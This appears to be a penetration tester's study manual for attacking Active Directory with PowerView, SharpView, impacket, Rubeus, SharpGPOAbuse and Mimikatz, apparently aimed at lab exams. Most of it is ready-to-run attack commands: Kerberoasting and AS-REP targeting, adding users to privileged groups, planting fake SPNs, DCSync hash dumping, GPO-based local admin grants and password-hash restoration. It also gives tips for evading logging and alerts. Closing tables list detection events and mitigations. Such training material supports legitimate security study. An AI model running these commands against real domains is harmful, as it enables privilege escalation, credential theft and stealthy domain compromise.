# PowerView & AD Enumeration — Comprehensive Field Manual
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ QREF_HUB]]

> [!TLDR]
> **WHEN:** You have domain user credentials and need to map AD relationships, identify misconfigurations, or find paths to Domain Admin.
>
> **FLOW:** IMPORT MODULE → EXPORT BASELINE → HUNT MISCONFIGURATIONS (Users/Groups/ACLs/Trusts) → ABUSE PATHS → VERIFY → CLEANUP
>
> **PRIMARY CHECKS:** `Get-Domain*` / `SharpView.exe` → `Find-InterestingDomainAcl` → `Find-ManagedSecurityGroups` → `Get-DomainTrustMapping`
>
> **GOAL:** Map attack paths, identify high-value targets, and execute targeted AD abuses (Kerberoasting, AS-REP, ACL chains, Trust pivots, GPO abuse) without relying on traditional software vulnerabilities.

---

## 🎯 OBJECTIVE

Leverage PowerView (PowerShell, object-based, highly flexible) and SharpView (.NET, string-based, stealthy) to enumerate Active Directory. The core concept is mapping relationships to find the misconfigurations that lead to Domain Admin. 

> [!NOTE]
> **PowerView vs. SharpView:** 
> - **PowerView:** Outputs *objects*. Ideal for piping, filtering (`Where-Object`), and complex logic.
> - **SharpView:** Outputs *strings*. Ideal for stealth, bypassing PowerShell Script Block Logging (Event ID 4104) and AMSI. Use its built-in `-Properties` flag instead of `Select-Object`.

---

# 🔎 01 — DISCOVERY

## Automated / Initial Baseline
```powershell
# Load the module
Import-Module .\PowerView.ps1

# Get domain baseline info
Get-Domain
(Get-DomainUser).count

# 💡 PRO TIP: Export ALL users to CSV immediately for offline grep/search. 
# It is much faster to search a local file than to query the DC repeatedly and trigger alerts.
Get-DomainUser * -Domain inlanefreight.local | Select-Object name,samaccountname,description,memberof,pwdlastset,lastlogontimestamp,admincount,useraccountcontrol | Export-Csv .\users.csv -NoTypeInformation
```

## Manual / Targeted Enumeration

### 1. User Hunting
```powershell
# Detailed user info (PowerView)
Get-DomainUser -Identity harry.jones | Select-Object name,samaccountname,description,memberof,whencreated,pwdlastset,lastlogontimestamp,admincount,useraccountcontrol

# SharpView Equivalent (Stealth)
.\SharpView.exe Get-DomainUser -Identity harry.jones -Properties name,samaccountname,description,memberof,pwdlastset,useraccountcontrol

# Password Spraying Intelligence: Find accounts with passwords older than 90 days
Get-DomainUser -Properties samaccountname,pwdlastset,lastlogon | Where-Object { $_.pwdlastset -lt (Get-Date).AddDays(-90) } | Select-Object samaccountname, pwdlastset, lastlogon | Sort-Object -Property pwdlastset
```

### 2. Group Hunting
```powershell
# List all domain groups
Get-DomainGroup -Properties Name

# Find all groups with admincount=1 (Protected Groups)
.\SharpView.exe Get-DomainGroup -AdminCount

# Find groups that have a delegated manager (Prime targets for GenericWrite abuse)
Find-ManagedSecurityGroups | Select-Object GroupName, ManagerName

# Get detailed membership of a specific group
Get-DomainGroupMember -Identity 'Help Desk'
```

### 3. Trust & Cross-Domain Hunting
```powershell
# Recursively map ALL reachable trusts
Get-DomainTrustMapping

# Native Windows alternative
nltest /domain_trusts /all_trusts /v

# Find users from OTHER domains who are members of groups in the CURRENT domain
Get-DomainForeignGroupMember

# Find users in the CURRENT domain who have rights in OTHER domains
Get-DomainForeignUser
```

### 4. ACL & Share Hunting
```powershell
# Find all objects with modification rights over non-built-in objects ("Needle in a Haystack")
Find-InterestingDomainAcl -Domain inlanefreight.local -ResolveGUIDs | Export-Csv .\interesting_acls.csv -NoTypeInformation

# Check all ACLs on a specific user (ResolveGUIDs makes rights human-readable)
Get-DomainObjectAcl -Identity harry.jones -ResolveGUIDs

# List shares on a target machine and check permissions
Get-NetShare -ComputerName SQL01
Get-PathAcl "\\SQL01\DB_backups"
```

> [!CHECK]  
> **Common Findings Matrix to hunt for in CSV exports:**
> - **AS-REP Roasting:** `useraccountcontrol` contains `DONT_REQ_PREAUTH`
> - **Kerberoasting:** `serviceprincipalname` (SPN) is not null
> - **Delegation Abuse:** `useraccountcontrol` contains `TRUSTED_FOR_DELEGATION` or `TRUSTED_TO_AUTH`
> - **Exposed Credentials:** Text in the `description` field
> - **Stale Accounts:** `pwdlastset` > 1 year ago

---

# 🧭 02 — DECISION TREE & ABUSABLE RIGHTS MATRIX

```text
                  DOMAIN ACCESS ACQUIRED
                           │
                           ▼
                  What is my goal?
                     │         │
                    MAP       EXPLOIT
                     │         │
                     ▼         ▼
               BloodHound   Hunt Specific
               (SharpHound) Misconfigs
                              │
            ┌─────────────────┼─────────────────┐
            ▼                 ▼                 ▼
       USER HUNTS        GROUP HUNTS        ACL HUNTS
            │                 │                 │
            ▼                 ▼                 ▼
    AS-REP / Kerberos   Managed Groups    Find-Interesting
    PreAuth Disabled    (GenericWrite)    DomainAcl
            │                 │                 │
            ▼                 ▼                 ▼
    Password Spray      Add self to     Abuse GenericWrite
    / Roast             high-priv group / WriteDacl
```

### ⚔️ The Abusable Rights Matrix
| ACL Right | Target Object | Impact / Abuse Potential | Severity |
|---|---|---|---|
| **ForceChangePassword** | User | Reset password without knowing the old one. | High (Destructive) |
| **GenericAll / GenericWrite** | User | Reset password, OR stealthily add SPN (Kerberoast) / disable PreAuth (AS-REP). | High |
| **GenericAll / GenericWrite** | Group | Add your controlled account to the group (e.g., Domain Admins). | Critical |
| **GenericAll / GenericWrite** | Computer | Perform Resource-Based Constrained Delegation (RBCD). | Critical |
| **WriteDacl** | Any Object | Modify the object's ACL to grant yourself Full Control or DCSync rights. | Critical |
| **WriteOwner** | Any Object | Take ownership of the object, then use WriteDacl to grant yourself access. | High |
| **Replication Rights** | Domain Root | Perform DCSync to dump all domain password hashes. | Critical |

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Roasting Targets (AS-REP & Kerberoast)
> [!WHEN] You need offline password hashes for users with weak configurations.

### CHECK
```powershell
# AS-REP Roasting (Pre-auth disabled)
.\SharpView.exe Get-DomainUser -KerberosPreauthNotRequired -Properties samaccountname,useraccountcontrol,memberof

# Kerberoasting (Users with SPNs)
.\SharpView.exe Get-DomainUser -SPN -Properties samaccountname,memberof,serviceprincipalname

# Delegation Abuse (Constrained)
.\SharpView.exe Get-DomainUser -TrustedToAuth -Properties samaccountname,useraccountcontrol,memberof

# Delegation Abuse (Unconstrained - LDAP Filter)
.\SharpView.exe Get-DomainUser -LDAPFilter "(userAccountControl:1.2.840.113556.1.4.803:=524288)"
```

### NEXT
```text
Found targets?
 ├── YES → Export hashes via Rubeus/Impacket → Crack offline
 └── NO  → Move to ACL/Group hunting
```

---

## Attack Vector 2 — Managed Group Takeover (GenericWrite)
> [!WHEN] A low-privilege user manages a high-privilege group, granting them `GenericWrite`.

### CHECK
```powershell
# 1. Identify the manager of a target group
Get-DomainManagedSecurityGroup | Where-Object GroupName -match "Security Operations"

# 2. Get the SID of the manager (e.g., joe.evans)
$sid = ConvertTo-SID joe.evans

# 3. Verify the manager has GenericWrite permissions on the group
Get-DomainObjectAcl -Identity 'Security Operations' | Where-Object { $_.SecurityIdentifier -eq $sid }
```

### EXPLOIT
```powershell
# Add your controlled user to the group (PowerView)
Add-DomainGroupMember -Identity 'Security Operations' -Members 'your_compromised_user'

# Alternative Exploit (Native Windows, less noisy)
net group "Security Operations" your_compromised_user /add /domain
```

---

## Attack Vector 3 — Stealthy User Compromise (GenericWrite)
> [!WHEN] You have `GenericWrite` over a user. **Avoid** `ForceChangePassword` as it alerts the user and generates helpdesk tickets.

### EXPLOIT
```powershell
# 1. Add a fake SPN to the target user to make them Kerberoastable
Set-DomainObject -Identity target_user -Set @{'serviceprincipalname'='fake/spn'}

# 2. Perform Kerberoasting against the new SPN (using Impacket or Rubeus)
# impacket-GetUserSPNs ignite.local/attacker:Password@1 -request-user target_user
```

---

## Attack Vector 4 — DCSync Rights Hunting & Execution
> [!WHEN] You need to find who already has DCSync rights, or verify if your ACL abuse granted them.

### CHECK
```powershell
# 1. Find all SIDs with Replication rights on the domain root
$dcsync_sids = Get-ObjectACL "DC=inlanefreight,DC=local" -ResolveGUIDs | Where-Object { 
    ($_.ActiveDirectoryRights -match 'GenericAll') -or 
    ($_.ObjectAceType -match 'Replication-Get')
} | Select-Object -ExpandProperty SecurityIdentifier

# 2. Resolve SIDs to usernames
$dcsync_sids | ForEach-Object { Convert-SidToName $_ }
```

### EXPLOIT
```bash
# Execute DCSync using a compromised account with these rights (from Linux attack box)
impacket-secretsdump ignite.local/compromised_user:Password@1@192.168.1.11
```

---

## Attack Vector 5 — Trust Pivoting & Foreign Group Abuse
> [!WHEN] You are in a child/trusted domain and want to pivot to the parent/forest root.

### CHECK
```powershell
# Find users from OTHER domains who are members of groups in the CURRENT domain
Get-DomainForeignGroupMember -Domain <Target_Domain>

# Resolve a foreign SID to a readable username
Convert-SidToName S-1-5-21-888139820-103978830-333442103-1602
```

### EXPLOIT (Conceptual: ExtraSids)
1. Compromise a user in the Child Domain.
2. Use Mimikatz to inject the `Enterprise Admins` SID (from the Parent Domain) into the user's `sidHistory` attribute.
3. Request a TGT for the user. The Parent Domain respects the `sidHistory` (due to lack of SID filtering in parent-child trusts) and grants Enterprise Admin access.

---

## Attack Vector 6 — GPO Abuse
> [!WHEN] You have Write permissions on a GPO linked to a target machine.

### EXPLOIT
```cmd
# Use SharpGPOAbuse to add your user as a local admin on target machines via the GPO
SharpGPOAbuse.exe --AddComputerTask --TaskName "Update" --Author "NT AUTHORITY\SYSTEM" --Command "cmd.exe" --Arguments "/c net localgroup administrators attacker /add" --GPOName "Vulnerable_GPO"
```

---

# 🧪 04 — VERIFICATION

After exploitation, verify your new access or changes:

```powershell
# Verify group membership
Get-DomainGroupMember -Identity 'Target Group'

# Verify ACL changes
Get-DomainObjectAcl -Identity target_user -ResolveGUIDs

# Verify local admin access across the domain (Meta-function, much faster than manual looping)
Find-LocalAdminAccess
```

> [!SUCCESS]  
> If `Find-LocalAdminAccess` returns multiple hosts, you have lateral movement paths.  
> If `Get-DomainGroupMember` shows your user in Domain Admins, you have won.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Revert destructive changes to avoid helpdesk tickets and blue team alerts. If you forcefully changed a user's password, revert it.

### Remove Fake SPN
```powershell
Set-DomainObject -Identity target_user -Clear serviceprincipalname
```

### Remove Group Member
```powershell
Remove-DomainGroupMember -Identity 'Target Group' -Members 'your_user'
```

### Restore Password (If ForceChangePassword was used)
```text
# Requires DCSync access to get original hash, then Mimikatz to restore (needs Debug/SeRestorePrivilege, typically via SYSTEM)
mimikatz # lsadump::setntlm /user:target_user /ntlm:<ORIGINAL_NTLM_HASH>
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
AD ENUMERATION FLOW
│
├── 1. BASELINE: (Get-DomainUser).count → Export ALL to CSV immediately.
│
├── 2. USER HUNT: Filter CSV for DONT_REQ_PREAUTH, SPNs, old pwdlastset, description leaks.
│
├── 3. GROUP HUNT: Find-ManagedSecurityGroups → Check GenericWrite → Add self.
│
├── 4. ACL HUNT: Find-InterestingDomainAcl → Abuse GenericWrite/WriteDacl stealthily (Fake SPN > ForceChangePassword).
│
├── 5. TRUST HUNT: Get-DomainTrustMapping → Get-DomainForeignGroupMember → Pivot via weakest domain.
│
└── 6. ENDGAME: DCSync Rights Hunting → secretsdump.py → Cleanup.
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command |
|---|---|
| **Count users** | `(Get-DomainUser).count` |
| **Export users** | `Get-DomainUser * \| Select-Object name,samaccountname,description,pwdlastset,admincount \| Export-Csv .\users.csv` |
| **Find AS-REP targets** | `Get-DomainUser -KerberosPreauthNotRequired` |
| **Find Kerberoast targets** | `Get-DomainUser -SPN` |
| **Find managed groups** | `Find-ManagedSecurityGroups \| select GroupName, ManagerName` |
| **Add to group** | `Add-DomainGroupMember -Identity 'Group' -Members 'User'` |
| **Find interesting ACLs** | `Find-InterestingDomainAcl -ResolveGUIDs` |
| **Check object ACL** | `Get-DomainObjectAcl -Identity <Target> -ResolveGUIDs` |
| **Add fake SPN (Stealth)** | `Set-DomainObject -Identity forend -Set @{'serviceprincipalname'='fake/spn'}` |
| **Map trusts** | `Get-DomainTrustMapping` |
| **Find foreign users** | `Get-DomainForeignGroupMember` |
| **Find local admin access** | `Find-LocalAdminAccess` |
| **Resolve SID** | `Convert-SidToName S-1-5-21-3842939050-3880317879-2865463114` |
| **List shares** | `Get-NetShare -ComputerName 172.16.5.25` |
| **Check share ACL** | `Get-PathAcl "\\172.16.5.25\<SHARE>"` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack / Weakness | Detection (Event IDs) | Mitigation |
|---|---|---|
| **AS-REP Roasting** | Event ID 4768 (Kerberos TGT request) without pre-auth | Enforce "Require Kerberos Preauthentication" for all users |
| **Kerberoasting** | Event ID 4769 (Kerberos Service Ticket requested) with RC4 encryption | Use strong, long passwords (25+ chars) for service accounts; disable RC4 |
| **Password Spraying** | Multiple Event ID 4625 (Failed Logon) across many accounts from one IP | Enforce account lockout policies; monitor for distributed, low-and-slow login attempts |
| **Managed Group Abuse** | Event ID 4728/4732 (Member added to group) | Regularly audit `managedBy` attributes; restrict `GenericWrite` on critical groups |
| **ACL Modification** | Event ID 5136 (Directory Service Object Modified) | Regularly audit ACLs on high-value groups (Domain Admins, DnsAdmins) |
| **DCSync Abuse** | Event ID 4662 with `DS-Replication-Get-Changes` from a non-DC IP | Restrict replication rights strictly to actual Domain Controller computer accounts |
| **PowerView Execution** | PowerShell Script Block Logging (Event ID 4104) | ConstrainLanguageMode; use AMSI; monitor for SharpView usage instead |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **1. The CSV Rule:** Always export your initial user list to a CSV. It is much faster to `grep` a local file for keywords like "admin", "svc", or "backup" than to query the Domain Controller repeatedly and trigger alerts.
> 
> **2. Stealth > Destruction:** `GenericWrite` on a User does not mean you have to reset their password. Adding an SPN for Kerberoasting is much stealthier and avoids immediate helpdesk alerts.
> 
> **3. Trust Direction ≠ Access Direction:** In a one-way trust where A trusts B, users in B can access A. Always attack the weakest domain in a trust relationship first.
> 
> **4. Local Admin Matters:** A user doesn't need to be a Domain Admin to own a critical server if they are a local admin on it. Use `Find-LocalAdminAccess`.
> 
> **5. Foreign Security Principals:** `Find-ForeignGroup` are often the hidden bridge to compromising a parent or child domain. Admins lazily add cross-domain users to "fix a quick issue," creating permanent backdoors.

---

### 🧪 PRACTICE CHECKLIST
- [ ] Run `(Get-DomainUser).count` and export the results to a CSV.
- [ ] Identify all AS-REP Roastable users in the lab environment.
- [ ] Use `Find-ManagedSecurityGroups` to find a group with a delegated manager, then verify `GenericWrite` via `Get-DomainObjectAcl`.
- [ ] Find a user with a password older than 180 days and analyze their group memberships.
- [ ] Practice translating a PowerView command (e.g., `Get-DomainUser -SPN`) into its SharpView equivalent.
- [ ] Use `Find-InterestingDomainAcl` to identify a user with `GenericWrite` over another user, then practice adding a fake SPN.

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ QREF_HUB]]  ·  Manual home → [[README]]

